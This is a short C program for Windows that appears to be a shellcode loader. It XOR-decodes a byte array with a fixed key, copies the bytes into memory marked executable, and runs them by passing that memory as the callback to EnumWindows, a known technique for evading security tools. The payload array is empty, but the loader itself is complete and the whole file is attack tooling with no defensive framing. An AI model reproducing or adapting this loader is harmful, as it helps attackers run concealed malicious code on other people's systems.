#include <stdio.h>
#include <Windows.h>

unsigned char encrypted[] = "";

void decrypt(unsigned char* encrypted, int len, unsigned char key) {
	for (int i = 0; i < len; i++) {
		encrypted[i] ^= key;
	}
}

int main() {

	unsigned char key = 0xAA;
	int len = sizeof(encrypted);

	decrypt(encrypted, len, key);

	HANDLE hAlloc = VirtualAlloc(
		NULL,
		sizeof(encrypted),
		MEM_COMMIT | MEM_RESERVE,
		PAGE_EXECUTE_READWRITE);

	memcpy(hAlloc, encrypted, sizeof(encrypted));

	//EnumChildWindows((HWND)NULL, (WNDENUMPROC)hAlloc, NULL);

	EnumWindows(
		(WNDENUMPROC)hAlloc,
		NULL
	);
	return 0;
}